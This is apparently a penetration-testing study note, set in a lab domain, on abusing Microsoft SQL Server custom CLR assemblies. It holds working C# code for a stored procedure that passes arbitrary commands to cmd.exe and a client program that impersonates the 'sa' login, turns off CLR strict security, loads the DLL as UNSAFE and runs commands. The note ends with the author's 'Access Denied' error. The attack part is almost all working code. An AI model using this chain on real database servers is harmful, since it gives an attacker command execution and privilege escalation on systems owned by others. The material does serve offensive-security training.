# Custom Assemblies

* If a database has the TRUSTWORTHY property set
  * Use CREATE ASSEMBLY statement to import a managed DLL and execute methods in it

We have to create one DLL

```csharp
using System;
using Microsoft.SqlServer.Server;
using System.Data.SqlTypes;
using System.Diagnostics;

namespace SQLCusAssem
{
    public class StoredProcedures
    {   
        [Microsoft.SqlServer.Server.SqlProcedure]
        public static void cmdExec (SqlString execCommand)
        {   
            Process proc = new Process();
            proc.StartInfo.FileName = @"C:\Windows\System32\cmd.exe";
            proc.StartInfo.Arguments = string.Format(@" /C {0}", execCommand);
            proc.StartInfo.UseShellExecute = false;
            proc.StartInfo.RedirectStandardOutput = true;
            proc.Start();

            SqlDataRecord record = new SqlDataRecord(new SqlMetaData("output", System.Data.SqlDbType.NVarChar, 4000));
            SqlContext.Pipe.SendResultsStart(record);
            record.SetString(0, proc.StandardOutput.ReadToEnd().ToString());
            SqlContext.Pipe.SendResultsRow(record);
            SqlContext.Pipe.SendResultsEnd();

            proc.WaitForExit();
            proc.Close();
        }   
    }   
}
```

Once we have the compiled DLL, we have to figure it out the way to upload to MS-SQL server.

```csharp
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Data.SqlClient;

namespace SQLCE3
{
    internal class Program
    {
        static void Main(string[] args)
        {
            string sqlServer = "mssqlsrv.xdrlab.local";
            string database = "master";
            string conString = "Server = " + sqlServer + "; Database = " + database + "; Integrated Security = True;";
            SqlConnection con = new SqlConnection(conString);

            try
            {
                con.Open();
                Console.WriteLine("Auth success!");
            }
            catch
            {
                Console.WriteLine("Auth failed!");
                Environment.Exit(0);
            }   

            String impersonateUser = "EXECUTE AS LOGIN = 'sa';";
            String use_msdb = "use msdb;";
            String show_options = "EXEC sp_configure 'show advanced options',1; RECONFIGURE;";
            String clr_enabled = "EXEC sp_configure 'clr enabled',1; RECONFIGURE;";
            String disable_clr_strict = "EXEC sp_configure 'clr strict security', 0; RECONFIGURE;";
            String create_assem = "CREATE ASSEMBLY myAssembly FROM 'c:\\Windows\\Tasks\\SQLCusAssem.dll' WITH PERMISSION_SET = UNSAFE;";
            String create_procedure = " CREATE PROCEDURE [dbo].[cmdExec] @execCommand NVARCHAR (4000) AS EXTERNAL NAME [myAssembly].[StoredProcedures].[cmdExec];";
            String execution = "EXEC cmdExec 'whoami'";
                
            SqlCommand command = new SqlCommand(impersonateUser, con);
            SqlDataReader reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(use_msdb, con);
            reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(show_options, con);
            reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(clr_enabled, con);
            reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(disable_clr_strict, con);
            reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(create_assem, con);
            reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(create_procedure, con);
            reader = command.ExecuteReader();
            reader.Close();

            command = new SqlCommand(execution, con);
            reader = command.ExecuteReader();
            reader.Close();

            con.Close();

        }
    }
}
```

<mark style="color:red;">I got "Access Denied to SQLCusAssem.dll" error msg</mark>
